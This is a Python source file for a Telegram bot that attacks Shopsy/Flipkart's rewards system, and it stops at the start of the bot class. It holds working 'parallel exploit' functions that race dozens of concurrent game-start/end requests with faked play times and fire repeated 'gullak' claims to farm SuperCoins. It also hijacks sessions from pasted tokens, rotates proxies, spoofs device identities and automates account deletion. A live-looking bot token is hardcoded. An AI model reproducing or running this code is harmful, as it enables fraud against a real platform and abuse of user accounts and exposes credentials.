#!/usr/bin/env python3
"""
Shopsy Telegram Bot - Complete Version
- JSON Login support
- OTP Login support  
- Parallel Game Exploit
- Account Deletion
"""

import os
import sys
import json
import time
import uuid
import asyncio
import aiohttp
import requests
from pathlib import Path
from typing import Any, List, Dict, Optional
from dataclasses import dataclass, field
from datetime import datetime

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ConversationHandler,
    ContextTypes,
    filters,
)
from telegram.constants import ParseMode

try:
    import uvloop
    uvloop.install()
except ImportError:
    pass

# ============================================================
# CONFIGURATION
# ============================================================
BOT_TOKEN = "8746728090:AAF7w6T38PdrSD5qYI0_1mVBStsLt8HS4Qw"
OWNER_ID = 5177144784
ALLOWED_USERS_FILE = "allowed_users.json"
DATA_DIR = Path("data")
DATA_DIR.mkdir(parents=True, exist_ok=True)

# Conversation states
(
    MAIN_MENU,
    LOGIN_MENU,
    OTP_PHONE,
    OTP_VERIFY,
    JSON_PASTE,
    ACCOUNTS_MENU,
    PLAY_MENU,
    PLAY_GAME_SELECT,
    PLAY_CONCURRENCY,
    PLAY_RUNNING,
    DELETE_MENU,
    DELETE_CONFIRM,
    DELETE_OTP,
) = range(13)

# ============================================================
# GAME CONFIGURATION
# ============================================================
GAMES = [
    {"id": "runner-3d", "name": "Super Runner", "play_time": 94, "gems": 200},
    {"id": "city-builder", "name": "City Builder", "play_time": 47, "gems": 100},
    {"id": "match-3", "name": "Fruit Crush", "play_time": 35, "gems": 100},
    {"id": "goods-triple", "name": "Grocery Match", "play_time": 40, "gems": 100},
    {"id": "ludo", "name": "Ludo", "play_time": 50, "gems": 100},
    {"id": "nazaria", "name": "Nazar Pop", "play_time": 45, "gems": 100},
]

DEFAULT_PARALLEL = 50
FAST_PLAY_SEC = 18
DEFAULT_PINCODE = "226001"

# ============================================================
# LOGGING
# ============================================================
class Logger:
    def __init__(self, debug_enabled: bool = True):
        self.debug_enabled = debug_enabled
        self.start = time.time()
        self._messages = []
    
    def _ts(self):
        return datetime.now().strftime("%H:%M:%S")
    
    def info(self, msg):
        log_msg = f"[{self._ts()}] {msg}"
        self._messages.append(log_msg)
        print(f"[+] {msg}", flush=True)
        return log_msg
    
    def ok(self, msg):
        log_msg = f"[{self._ts()}] [+] {msg}"
        self._messages.append(log_msg)
        print(f"[+] {msg}", flush=True)
        return log_msg
    
    def warn(self, msg):
        log_msg = f"[{self._ts()}] [!] {msg}"
        self._messages.append(log_msg)
        print(f"[!] {msg}", flush=True)
        return log_msg
    
    def error(self, msg):
        log_msg = f"[{self._ts()}] [-] {msg}"
        self._messages.append(log_msg)
        print(f"[-] {msg}", flush=True)
        return log_msg
    
    def debug(self, msg, data=None):
        if not self.debug_enabled:
            return
        print(f"[DEBUG] {msg}")
        if data:
            print(json.dumps(data, indent=2, ensure_ascii=False))
    
    def get_messages(self) -> List[str]:
        return self._messages
    
    def clear(self):
        self._messages = []

log = Logger(debug_enabled=True)

# ============================================================
# PROXY HANDLING
# ============================================================
PROXY_FILE = "normal_proxies.txt"

def load_proxies():
    try:
        with open(PROXY_FILE, 'r') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        return []

def get_working_proxy(proxy_pool=None):
    if not proxy_pool:
        proxy_pool = load_proxies()
    if not proxy_pool:
        return None
    for proxy in proxy_pool[:10]:
        try:
            session = requests.Session()
            session.proxies = {'http': proxy, 'https': proxy}
            test_url = "https://2.rome.api.flipkart.com/4/register/app"
            resp = session.get(test_url, timeout=5)
            if resp.status_code in [200, 406]:
                return proxy
        except:
            continue
    return proxy_pool[0] if proxy_pool else None

# ============================================================
# SHOPSY CLIENT (Async for Games)
# ============================================================
ROME_TEMPLATE = "https://{dc}.rome.api.flipkart.net"
APP_VERSION = "2291175"
DEVICE_MODEL = "Pixel 9a"
DEVICE_BRAND = "Google"

@dataclass
class ShopsySession:
    device_id: str = field(default_factory=lambda: uuid.uuid4().hex)
    visit_id: str = field(default_factory=lambda: f"{uuid.uuid4().hex}-{int(time.time() * 1000)}")
    dc_id: str = "1"
    at: str = ""
    sn: str = ""
    vid: str = ""
    secure_token: str = ""
    secure_cookie: str = ""
    account_id: str = ""
    user_name: str = ""
    is_logged_in: bool = False
    phone: str = ""
    email: str = ""


def _extract_dc_id(data: dict[str, Any], http_status: int) -> str | None:
    is_dc = http_status == 406 or data.get("STATUS_CODE") == 406
    if not is_dc:
        return None
    if data.get("ERROR_MESSAGE") != "DC Change" and data.get("ERROR_CODE") != 2000:
        return None
    dc_info = (data.get("META_INFO") or {}).get("dcInfo") or data.get("RESPONSE") or {}
    dc_id = dc_info.get("id")
    return str(dc_id) if dc_id else None


class AsyncShopsyClient:
    def __init__(self, log: Logger = None, fast: bool = True):
        self.log = log or Logger()
        self.fast = fast
        self.ctx = ShopsySession()
        self._user_cache = None
        self._session: Optional[aiohttp.ClientSession] = None
        self._last_dc_meta: dict[str, Any] | None = None
        self.base_url = ROME_TEMPLATE.format(dc=self.ctx.dc_id)
    
    async def __aenter__(self):
        connector = aiohttp.TCPConnector(
            limit=0,
            limit_per_host=0,
            ttl_dns_cache=300,
            enable_cleanup_closed=True
        )
        self._session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=30)
        )
        return self
    
    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self._session:
            await self._session.close()
    
    def _sync_urls(self):
        self.base_url = ROME_TEMPLATE.format(dc=self.ctx.dc_id)
    
    def _url(self, path: str) -> str:
        return f"{self.base_url}{path}"
    
    @staticmethod
    def _path_from_url(url: str) -> str:
        for path in ("/4/page/fetch", "/1/action/view", "/1/shopsy/games"):
            if path in url:
                return path
        if url.startswith("http"):
            idx = url.find("/", 8)
            return url[idx:] if idx != -1 else url
        return url
    
    @property
    def x_user_agent(self) -> str:
        return (
            f"Mozilla/5.0 (Linux; Android 15; {DEVICE_MODEL} Build/BD4A.250505.003) "
            f"FKUA/Retail/{APP_VERSION}/Android/Mobile "
            f"({DEVICE_BRAND}/{DEVICE_MODEL}/{self.ctx.device_id})"
        )
    
    def _partner_headers(self, *, layout: bool = False) -> dict[str, str]:
        headers = {
            "User-Agent": "okhttp/4.9.2",
            "Content-Type": "application/json; charset=UTF-8",
            "Accept-Encoding": "gzip",
            "X-PARTNER-CONTEXT": '{"source":"reseller"}',
            "FK-TENANT-ID": "SHOPSY",
            "business": "reseller",
            "X-User-Agent": self.x_user_agent,
            "X-Visit-Id": self.ctx.visit_id,
            "X-NewRelic-ID": "VwEHU1dSCxABUVlaAAQHU1UA",
        }
        if layout:
            headers["X-Layout-Version"] = '{"appVersion":"910000","frameworkVersion":"1.0"}'
        if self.ctx.at:
            headers["at"] = self.ctx.at
        if self.ctx.sn:
            headers["sn"] = self.ctx.sn
        if self.ctx.secure_token:
            headers["secureToken"] = self.ctx.secure_token
        if self.ctx.secure_cookie:
            headers["secureCookie"] = self.ctx.secure_cookie
        return headers
    
    def _game_headers(self) -> dict[str, str]:
        return {
            "User-Agent": "okhttp/4.9.2",
            "Content-Type": "application/json; charset=UTF-8",
            "Accept-Encoding": "gzip",
            "x-user-agent": self.x_user_agent,
            "sessionid": "session_id",
            "X-NewRelic-ID": "VwEHU1dSCxABUVlaAAQHU1UA",
        }
    
    def _switch_dc(self, dc_id: str) -> None:
        if self.ctx.dc_id == dc_id:
            return
        old = self.ctx.dc_id
        self.ctx.dc_id = dc_id
        self._sync_urls()
        self.log.info(f"DC Change: {old} -> {dc_id} | host={self.base_url}")
    
    def _capture_secure_cookie(self, response: aiohttp.ClientResponse) -> None:
        secure_cookie = response.headers.get("securecookie") or response.headers.get("secureCookie")
        if secure_cookie:
            self.ctx.secure_cookie = secure_cookie
    
    def _apply_session(self, data):
        session = data.get("SESSION") or {}
        if not session:
            return
        self.ctx.at = session.get("at") or self.ctx.at
        self.ctx.sn = session.get("sn") or self.ctx.sn
        self.ctx.vid = session.get("vid") or self.ctx.vid
        self.ctx.secure_token = session.get("secureToken") or self.ctx.secure_token
        self.ctx.account_id = session.get("accountId") or self.ctx.account_id
        self.ctx.is_logged_in = bool(session.get("isLoggedIn"))
        if session.get("firstName"):
            last = session.get("lastName") or ""
            self.ctx.user_name = f"{session['firstName']} {last}".strip()
    
    async def _post_json(
        self,
        url: str,
        payload: dict[str, Any],
        *,
        game: bool = False,
        layout: bool = False,
    ) -> dict[str, Any]:
        path = self._path_from_url(url)
        
        for attempt in range(5):
            active_url = self._url(path)
            headers = self._game_headers() if game else self._partner_headers(layout=layout)
            
            if self._session is None:
                raise RuntimeError("Session not initialized. Use 'async with' context manager.")
            
            try:
                self.log.debug(f"POST {active_url} (dc={self.ctx.dc_id}, try={attempt + 1})", payload)
                async with self._session.post(active_url, json=payload, headers=headers) as response:
                    self._capture_secure_cookie(response)
                    data = await response.json()
                    
                    dc_id = _extract_dc_id(data, response.status)
                    if dc_id:
                        self._last_dc_meta = (data.get("META_INFO") or {}).get("dcInfo") or data.get("RESPONSE")
                        self._switch_dc(dc_id)
                        continue
                    
                    self.log.debug(f"Response HTTP {response.status}", data)
                    
                    if not game:
                        self._apply_session(data)
                    
                    if response.status >= 400 or (data.get("STATUS_CODE") or 200) >= 400:
                        err = data.get("ERROR_MESSAGE") or data
                        raise RuntimeError(f"HTTP {response.status}: {err}")
                    
                    return data
                    
            except aiohttp.ClientError as e:
                if attempt == 4:
                    raise RuntimeError(f"Request failed after 5 attempts: {e}")
                await asyncio.sleep(1 * (attempt + 1))
                continue
        
        raise RuntimeError("Max retry attempts exceeded")
    
    # ============================================================
    # LOGIN METHODS
    # ============================================================
    
    async def bootstrap(self) -> None:
        self.log.info(f"Session bootstrap (DC {self.ctx.dc_id})...")
        payload = {
            "pageUri": "/shopsy2-login-page-store",
            "pageContext": {
                "pageHashKey": None,
                "slotContextMap": None,
                "paginationContextMap": None,
                "stateInfoMap": None,
                "slotIdInfoMap": None,
                "paginatedFetch": False,
                "pageNumber": 1,
                "fetchAllPages": False,
                "networkSpeed": 3000,
                "trackingContext": None,
                "fetchSeoData": False,
            },
            "partnerContext": None,
            "locationContext": {"pincode": DEFAULT_PINCODE},
            "requestContext": None,
        }
        data = await self._post_json(self._url("/4/page/fetch"), payload, layout=True)
        has_cookie = "yes" if self.ctx.secure_cookie else "no"
        self.log.ok(
            f"Bootstrap OK | dc={self.ctx.dc_id} | vid={self.ctx.vid or 'N/A'} | cookie={has_cookie}"
        )
    
    async def send_otp(self, phone: str) -> str:
        phone = phone.strip().replace("+91", "").replace(" ", "")
        self.log.info(f"OTP bheja ja raha hai: +91{phone}")
        payload = {
            "actionRequestContext": {
                "type": "LOGIN_IDENTITY_VERIFY_SHOPSY2",
                "loginId": phone,
                "loginIdPrefix": "+91",
                "phoneNumberFormat": "E164",
                "addAppHash": True,
                "loginType": "MOBILE",
                "verificationType": "OTP",
                "sourceContext": "DEFAULT",
                "clientQueryParamMap": None,
            }
        }
        data = await self._post_json(self._url("/1/action/view"), payload)
        response_ctx = data.get("RESPONSE", {}).get("actionResponseContext", {})
        if not data.get("RESPONSE", {}).get("actionSuccess"):
            raise RuntimeError(f"OTP send fail: {data}")
        request_id = response_ctx.get("requestId")
        if not request_id:
            attempts = response_ctx.get("remainingAttempts")
            ctx_type = response_ctx.get("type", "")
            if attempts == 0 or ctx_type == "LOGIN_VERIFY":
                raise RuntimeError(
                    "OTP nahi bheja — galat number ya 24h limit. Sahi 10-digit number try karo."
                )
            raise RuntimeError(f"OTP requestId nahi mila: {response_ctx}")
        self.log.ok(f"OTP bhej diya | requestId={request_id[:12]}...")
        self.ctx.phone = phone
        return request_id
    
    async def verify_otp(self, phone: str, otp: str, otp_request_id: str) -> None:
        phone = phone.strip().replace("+91", "").replace(" ", "")
        self.log.info("OTP verify ho raha hai...")
        payload = {
            "actionRequestContext": {
                "type": "LOGIN_SHOPSY2",
                "loginId": phone,
                "loginIdPrefix": "+91",
                "password": None,
                "otp": otp.strip(),
                "otpRequestId": otp_request_id,
                "remainingAttempts": 5,
                "phoneNumberFormat": "E164",
                "loginType": "MOBILE",
                "verificationType": "OTP",
                "sourceContext": "DEFAULT",
                "churned": False,
                "otpRegex": None,
                "data": None,
                "clientQueryParamMap": None,
            }
        }
        data = await self._post_json(self._url("/1/action/view"), payload)
        response_ctx = data.get("RESPONSE", {}).get("actionResponseContext", {})
        if not response_ctx.get("authenticationSuccess"):
            raise RuntimeError(f"Login fail: {data}")
        self.log.ok(f"Login OK | account={self.ctx.account_id} | name={self.ctx.user_name or 'User'}")
    
    # ============================================================
    # JSON LOGIN
    # ============================================================
    
    def import_session(self, tokens: dict) -> bool:
        try:
            self.ctx.at = tokens.get('at', '')
            self.ctx.sn = tokens.get('sn', '')
            self.ctx.secure_token = tokens.get('secureToken', '')
            self.ctx.secure_cookie = tokens.get('secureCookie', '')
            self.ctx.vid = tokens.get('vid', '')
            self.ctx.account_id = tokens.get('accountId', '')
            self.ctx.device_id = tokens.get('device_id', uuid.uuid4().hex)
            self.ctx.visit_id = tokens.get('visit_id', f"{uuid.uuid4().hex}-{int(time.time() * 1000)}")
            self.ctx.dc_id = tokens.get('dc_id', '1')
            self.ctx.user_name = tokens.get('userName', 'User')
            self.ctx.phone = tokens.get('phone', '')
            self.ctx.email = tokens.get('email', '')
            self.ctx.is_logged_in = True
            
            self._sync_urls()
            self.log.ok(f"Session imported | account={self.ctx.account_id} | name={self.ctx.user_name}")
            return True
        except Exception as e:
            self.log.warn(f"Session import failed: {e}")
            return False
    
    def export_session(self) -> dict:
        return {
            'at': self.ctx.at,
            'sn': self.ctx.sn,
            'secureToken': self.ctx.secure_token,
            'secureCookie': self.ctx.secure_cookie,
            'vid': self.ctx.vid,
            'accountId': self.ctx.account_id,
            'device_id': self.ctx.device_id,
            'visit_id': self.ctx.visit_id,
            'dc_id': self.ctx.dc_id,
            'userName': self.ctx.user_name,
            'phone': self.ctx.phone,
            'email': self.ctx.email,
        }
    
    # ============================================================
    # GAME METHODS
    # ============================================================
    
    def _game_already_done(self, game_id: str, user: dict) -> bool:
        for g in user.get("gameStats", {}).get("games", []):
            if g.get("gameId") == game_id and g.get("rewards", {}).get("isMaxGameBonusEarned"):
                return True
        return False
    
    async def games_api(self, route_uri: str, method: str, payload: dict[str, Any]) -> dict[str, Any]:
        body = {"requestMethod": method, "routeUri": route_uri, "payload": payload}
        return await self._post_json(self._url("/1/shopsy/games"), body, game=True)
    
    async def get_user(self, *, refresh: bool = False) -> dict[str, Any]:
        if not self.ctx.account_id:
            raise RuntimeError("Account ID missing — pehle login karo")
        if self._user_cache and not refresh:
            return self._user_cache
        data = await self.games_api(
            "user/get-user",
            "GET",
            {"userId": self.ctx.account_id, "userName": self.ctx.user_name or "User"},
        )
        if not data.get("success"):
            raise RuntimeError(f"get-user fail: {data}")
        self._user_cache = data["data"]
        return self._user_cache
    
    async def start_game(self, game: dict[str, Any]) -> str:
        start = await self.games_api(
            "game/game-started",
            "POST",
            {"userId": self.ctx.account_id, "gameId": game["id"]},
        )
        if not start.get("success"):
            raise RuntimeError(f"Game start failed: {start}")
        return start["data"]["sessionId"]
    
    async def end_game(self, game: dict[str, Any], session_id: str, play_time: int) -> dict[str, Any]:
        return await self.games_api(
            "game/game-ended",
            "POST",
            {
                "userId": self.ctx.account_id,
                "gameId": game["id"],
                "sessionId": session_id,
                "gemsEarned": game["gems"],
                "playTimeInSec": play_time,
            },
        )
    
    async def _play_seconds(self, game: dict[str, Any]) -> int:
        if not self.fast:
            return game["play_time"]
        if game["play_time"] >= 60:
            return game["play_time"]
        return min(game["play_time"], FAST_PLAY_SEC)
    
    async def claim_gullak(self, label: str = "Gullak") -> dict[str, Any] | None:
        self.log.info(f"{label} claim (SuperCoin)...")
        data = await self.games_api(
            "gullak/claim-gullak",
            "POST",
            {"userId": self.ctx.account_id},
        )
        if not data.get("success"):
            err = data.get("data", {}).get("errorMessage") or data
            self.log.warn(f"{label} skip/fail: {err}")
            return None
        result = data["data"]
        self._user_cache = None
        self.log.ok(
            f"{label} | login={result.get('loginRewardCoinsClaimed', 0)} | "
            f"games={result.get('gameRewardCoinsClaimed', 0)} | "
            f"today={result.get('totalCoinsEarnedToday', 0)}"
        )
        return result
    
    def print_summary(self) -> str:
        lines = [
            "=" * 56,
            "  SUPERCOIN SUMMARY",
            "=" * 56,
            f"  Account: {self.ctx.account_id}",
            f"  Name: {self.ctx.user_name or 'User'}",
            f"  DC: {self.ctx.dc_id}",
            "=" * 56,
        ]
        return "\n".join(lines)

# ============================================================
# SHOPSY CLIENT (Sync for Delete) - FULLY FIXED
# ============================================================
class ShopsyDeleteClient:
    def __init__(self, proxy: Optional[str] = None):
        self.proxy = proxy
        self.session = requests.Session()
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        
        # Generate FRESH device_id and visit_id (like standalone script)
        self.device_id = uuid.uuid4().hex
        self.visit_id = f"{uuid.uuid4().hex}-{int(time.time() * 1000)}"
        self.dc_id = "2"  # Start with DC 2 like standalone script
        
        # Tokens (will be set by import_session)
        self.at = ""
        self.sn = ""
        self.secure_token = ""
        self.secure_cookie = ""
        self.ud = ""
        self.vd = ""
        self.account_id = ""
        self.user_name = ""
        self.phone = ""
        self.email = ""
        
        # Headers
        self.base_headers = {
            "Content-Type": "application/json",
            "Accept": "*/*",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-IN,en;q=0.9",
            "Connection": "keep-alive",
            "Origin": "https://www.flipkart.com",
            "Referer": "https://www.flipkart.com/",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-site",
            "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 26_5 like Mac OS X) AppleWebKit/602.4.6 (KHTML, like Gecko) Mobile/14D27; fk_ios_app FKUA/Retail/11.13.1/iOS/Mobile (Apple/iPhone15,5 26.5/0BF9BDBB36AA49158B35FB06E65D8156)",
            "x-user-agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 26_5 like Mac OS X) AppleWebKit/602.4.6 (KHTML, like Gecko) Mobile/14D27; fk_ios_app FKUA/Retail/11.13.1/iOS/Mobile (Apple/iPhone15,5 26.5/0BF9BDBB36AA49158B35FB06E65D8156)",
            "flipkart_secure": "true",
        }
    
    def import_session(self, tokens: dict) -> bool:
        """Import session tokens - KEEPS fresh device_id like standalone script"""
        try:
            # Import tokens but DO NOT overwrite device_id/visit_id
            self.at = tokens.get('at', '')
            self.sn = tokens.get('sn', '')
            self.secure_token = tokens.get('secureToken', '')
            self.secure_cookie = tokens.get('secureCookie', '')
            self.ud = tokens.get('ud', '')
            self.vd = tokens.get('vd', '')
            self.account_id = tokens.get('accountId', '')
            self.user_name = tokens.get('userName', 'User')
            self.phone = tokens.get('phone', '')
            self.email = tokens.get('email', '')
            
            # Keep the FRESH device_id and visit_id from __init__
            # Do NOT use device_id from tokens
            
            if not self.at or not self.sn:
                log.error("Missing required tokens: at or sn")
                return False
            
            log.ok(f"Delete session imported | Account: {self.account_id} | Device: {self.device_id[:8]}...")
            return True
        except Exception as e:
            log.error(f"Delete session import failed: {e}")
            return False
    
    def _build_cookie(self) -> str:
        """Build cookie string with fresh device_id"""
        cookies = []
        if self.ud:
            cookies.append(f"ud={self.ud}")
        if self.vd:
            cookies.append(f"vd={self.vd}")
        return "; ".join(cookies)
    
    def _get_headers(self) -> dict:
        """Get complete headers for request"""
        headers = self.base_headers.copy()
        if self.at:
            headers["at"] = self.at
        if self.sn:
            headers["sn"] = self.sn
        if self.secure_token:
            headers["secureToken"] = self.secure_token
        if self.secure_cookie:
            headers["securecookie"] = self.secure_cookie
            headers["sc"] = self.secure_cookie
        
        cookie = self._build_cookie()
        if cookie:
            headers["Cookie"] = cookie
        
        return headers
    
    def _post(self, url: str, payload: dict, max_retries: int = 3) -> Optional[dict]:
        """Make POST request with DC change handling"""
        headers = self._get_headers()
        log.debug(f"DELETE POST {url} (DC: {self.dc_id})", payload)
        
        for attempt in range(max_retries):
            try:
                resp = self.session.post(url, json=payload, headers=headers, timeout=15)
                log.debug(f"Response: {resp.status_code}", resp.text[:500] if resp.text else "")
                
                # Handle 200 OK
                if resp.status_code == 200:
                    return resp.json()
                
                # Handle 406 DC Change
                if resp.status_code == 406:
                    try:
                        data = resp.json()
                        # Extract new DC from response
                        new_dc = None
                        
                        # Try different response formats
                        if "RESPONSE" in data and isinstance(data["RESPONSE"], dict):
                            new_dc = data["RESPONSE"].get("id")
                        if not new_dc and "META_INFO" in data:
                            dc_info = data["META_INFO"].get("dcInfo", {})
                            new_dc = dc_info.get("id")
                        if not new_dc and "RESPONSE" in data and isinstance(data["RESPONSE"], str):
                            # Sometimes RESPONSE is just the DC ID as string
                            new_dc = data["RESPONSE"]
                        
                        if new_dc and str(new_dc) != self.dc_id:
                            self.dc_id = str(new_dc)
                            log.warn(f"DC Change: switching to DC {self.dc_id}")
                            # Rebuild URL with new DC
                            url = f"https://{self.dc_id}.rome.api.flipkart.com/1/action/view"
                            continue
                        else:
                            log.warn(f"DC Change required but no new DC provided, trying DC 1")
                            self.dc_id = "1"
                            url = f"https://{self.dc_id}.rome.api.flipkart.com/1/action/view"
                            continue
                    except Exception as e:
                        log.warn(f"Error parsing 406 response: {e}")
                        # Try DC 1 as fallback
                        if self.dc_id != "1":
                            self.dc_id = "1"
                            url = f"https://{self.dc_id}.rome.api.flipkart.com/1/action/view"
                            continue
                        return None
                
                # Handle 206 AT expired
                if resp.status_code == 206:
                    log.error("AT token expired. Please login again.")
                    return None
                
                # Handle other errors
                if resp.status_code >= 400:
                    log.error(f"Request failed: {resp.status_code}")
                    return None
                    
            except Exception as e:
                log.error(f"Request error: {e}")
                if attempt == max_retries - 1:
                    return None
                time.sleep(1)
        
        return None
    
    def _get_url(self) -> str:
        """Get URL with current DC"""
        return f"https://{self.dc_id}.rome.api.flipkart.com/1/action/view"
    
    def verify_account_delete(self) -> bool:
        """Step 1: Verify account delete page"""
        log.info("Verifying account delete page...")
        url = self._get_url()
        payload = {"actionRequestContext": {"type": "VERIFY_ACCOUNT_DELETE"}}
        data = self._post(url, payload)
        if not data:
            return False
        return data.get("RESPONSE", {}).get("actionSuccess", False)
    
    def request_delete_otp(self) -> Optional[str]:
        """Step 2: Request OTP for account deletion"""
        log.info("Requesting OTP for account deletion...")
        url = self._get_url()
        payload = {"actionRequestContext": {"type": "ACCOUNT_DELETE_GENERATE_OTP"}}
        data = self._post(url, payload)
        if not data:
            return None
        
        # Extract flow instance ID
        flow_instance_id = data.get("RESPONSE", {}).get("actionResponseContext", {}).get("flowInstanceId")
        if not flow_instance_id:
            flow_instance_id = data.get("actionResponseContext", {}).get("flowInstanceId")
        
        if flow_instance_id:
            log.info(f"OTP request successful | flowInstanceId: {flow_instance_id[:20]}...")
            return flow_instance_id
        
        log.error(f"Failed to get flowInstanceId: {data}")
        return None
    
    def verify_delete_otp(self, flow_instance_id: str, otp: str) -> bool:
        """Step 3: Verify OTP and delete account"""
        log.info(f"Verifying OTP: {otp}")
        url = self._get_url()
        payload = {
            "actionRequestContext": {
                "type": "ACCOUNT_DELETE_VERIFY_OTP",
                "flowInstanceId": flow_instance_id,
                "otp": otp,
                "customerGrievance": ""
            }
        }
        data = self._post(url, payload)
        if not data:
            return False
        
        success = data.get("RESPONSE", {}).get("actionSuccess", False)
        if success:
            log.ok(f"✅ Account {self.account_id} successfully deleted!")
        else:
            error = data.get("RESPONSE", {}).get("errorMessage", "Unknown error")
            log.error(f"OTP verification failed: {error}")
        
        return success

# ============================================================
# PARALLEL EXPLOIT FUNCTIONS
# ============================================================

async def parallel_game_exploit(
    client: AsyncShopsyClient,
    game: dict[str, Any],
    parallel_count: int,
    start_sleep: float = 0.0,
    burst_delay: float = 0.0,
    progress_callback=None,
) -> tuple[int, List[str]]:
    game_id = game["id"]
    name = game["name"]
    logs = []
    
    def log_msg(msg, level="info"):
        logs.append(msg)
        if progress_callback:
            progress_callback(msg)
        if level == "info":
            client.log.info(msg)
        elif level == "warn":
            client.log.warn(msg)
        elif level == "ok":
            client.log.ok(msg)
    
    log_msg(f"🎮 Starting exploit: {name} × {parallel_count} parallel", "info")
    
    try:
        user = await client.get_user(refresh=True)
        if client._game_already_done(game_id, user):
            log_msg(f"⏭️ {name} already done today. Skipping.", "warn")
            return 0, logs
    except Exception as e:
        log_msg(f"⚠️ Could not check game status: {e}", "warn")
    
    play_time = await client._play_seconds(game)
    
    start_tasks = []
    for i in range(parallel_count):
        start_tasks.append(client.start_game(game))
        if start_sleep > 0:
            await asyncio.sleep(start_sleep)
    
    sessions = []
    start_results = await asyncio.gather(*start_tasks, return_exceptions=True)
    for i, result in enumerate(start_results):
        if isinstance(result, Exception):
            log_msg(f"Session {i} start failed: {result}", "warn")
        else:
            sessions.append(result)
    
    if not sessions:
        log_msg("❌ No sessions could be started", "warn")
        return 0, logs
    
    log_msg(f"✅ Started {len(sessions)} sessions", "ok")
    
    if burst_delay > 0:
        log_msg(f"⏳ Waiting {burst_delay}s before burst...", "info")
        await asyncio.sleep(burst_delay)
    
    end_tasks = [client.end_game(game, session, play_time) for session in sessions]
    
    total_coins = 0
    success_count = 0
    
    for future in asyncio.as_completed(end_tasks):
        try:
            result = await future
            if result.get("success"):
                coins = result["data"].get("coinsEarnedForGame", 0)
                total_coins += coins
                success_count += 1
                log_msg(f"✅ Session +{coins} coins", "ok")
            else:
                log_msg(f"⚠️ Session failed: {result}", "warn")
        except Exception as e:
            log_msg(f"⚠️ Session error: {e}", "warn")
    
    client._user_cache = None
    log_msg(f"✅ {name}: {success_count}/{len(sessions)} successful | Total: {total_coins} coins", "ok")
    return total_coins, logs


async def parallel_gullak_exploit(
    client: AsyncShopsyClient,
    parallel_count: int = 10,
    progress_callback=None,
) -> tuple[int, List[str]]:
    logs = []
    
    def log_msg(msg, level="info"):
        logs.append(msg)
        if progress_callback:
            progress_callback(msg)
        if level == "info":
            client.log.info(msg)
        elif level == "warn":
            client.log.warn(msg)
        elif level == "ok":
            client.log.ok(msg)
    
    log_msg(f"💰 GULLAK EXPLOIT: {parallel_count} parallel claims", "info")
    
    tasks = [client.claim_gullak(f"Gullak {i+1}") for i in range(parallel_count)]
    
    total_coins = 0
    success_count = 0
    
    for future in asyncio.as_completed(tasks):
        try:
            result = await future
            if result:
                coins = result.get("loginRewardCoinsClaimed", 0) + result.get("gameRewardCoinsClaimed", 0)
                total_coins += coins
                success_count += 1
                log_msg(f"✅ Gullak +{coins} coins", "ok")
        except Exception as e:
            log_msg(f"⚠️ Gullak claim error: {e}", "warn")
    
    log_msg(f"✅ GULLAK: {success_count} claims, total coins: {total_coins}", "ok")
    return total_coins, logs


async def run_all_games(
    client: AsyncShopsyClient,
    parallel_configs: Dict[str, int],
    start_sleep: float = 0.0,
    burst_delay: float = 0.0,
    progress_callback=None,
) -> tuple[int, List[str]]:
    total = 0
    all_logs = []
    
    for game in GAMES:
        game_id = game["id"]
        parallel_count = parallel_configs.get(game_id, DEFAULT_PARALLEL)
        
        if parallel_count <= 0:
            if progress_callback:
                progress_callback(f"⏭️ Skipping {game['name']} (0 parallel count)")
            continue
        
        coins, logs = await parallel_game_exploit(
            client, game, parallel_count, start_sleep, burst_delay, progress_callback
        )
        total += coins
        all_logs.extend(logs)
        await asyncio.sleep(1)
    
    return total, all_logs


async def run_single_game(
    client: AsyncShopsyClient,
    game_id: str,
    parallel_count: int,
    start_sleep: float = 0.0,
    burst_delay: float = 0.0,
    progress_callback=None,
) -> tuple[int, List[str]]:
    game = next((g for g in GAMES if g["id"] == game_id), None)
    if not game:
        if progress_callback:
            progress_callback(f"❌ Unknown game: {game_id}")
        return 0, []
    return await parallel_game_exploit(
        client, game, parallel_count, start_sleep, burst_delay, progress_callback
    )

# ============================================================
# ACCOUNT STORAGE
# ============================================================

def get_user_dir(user_id: int) -> Path:
    p = DATA_DIR / str(user_id)
    p.mkdir(parents=True, exist_ok=True)
    return p

def list_accounts(user_id: int) -> List[Path]:
    user_dir = get_user_dir(user_id)
    return [f for f in user_dir.glob("*.json") if f.is_file()]

def get_account_names(user_id: int) -> List[str]:
    return [f.stem for f in list_accounts(user_id)]

def save_account(user_id: int, account_name: str, tokens: dict):
    user_dir = get_user_dir(user_id)
    path = user_dir / f"{account_name}.json"
    with open(path, "w") as f:
        json.dump(tokens, f, indent=2)

def load_account(user_id: int, account_name: str) -> Optional[dict]:
    user_dir = get_user_dir(user_id)
    path = user_dir / f"{account_name}.json"
    if not path.exists():
        return None
    with open(path, "r") as f:
        return json.load(f)

def delete_account(user_id: int, account_name: str) -> bool:
    user_dir = get_user_dir(user_id)
    path = user_dir / f"{account_name}.json"
    if path.exists():
        path.unlink()
        return True
    return False

def generate_account_name(user_id: int) -> str:
    existing = get_account_names(user_id)
    i = 1
    while f"account{i}" in existing:
        i += 1
    return f"account{i}"

# ============================================================
# ALLOWED USERS
# ============================================================

def load_allowed_users() -> set:
    if not os.path.exists(ALLOWED_USERS_FILE):
        return {OWNER_ID}
    try:
        with open(ALLOWED_USERS_FILE, "r") as f:
            return set(json.load(f))
    except:
        return {OWNER_ID}

def save_allowed_users(users: set):
    with open(ALLOWED_USERS_FILE, "w") as f:
        json.dump(list(users), f)

ALLOWED_USERS = load_allowed_users()

def is_allowed(user_id: int) -> bool:
    return user_id in ALLOWED_USERS

def grant_access(user_id: int):
    ALLOWED_USERS.add(user_id)
    save_allowed_users(ALLOWED_USERS)

def revoke_access(user_id: int):
    if user_id != OWNER_ID:
        ALLOWED_USERS.discard(user_id)
        save_allowed_users(ALLOWED_USERS)

# ============================================================
# TELEGRAM BOT
# ============================================================

class ShopsyBot:
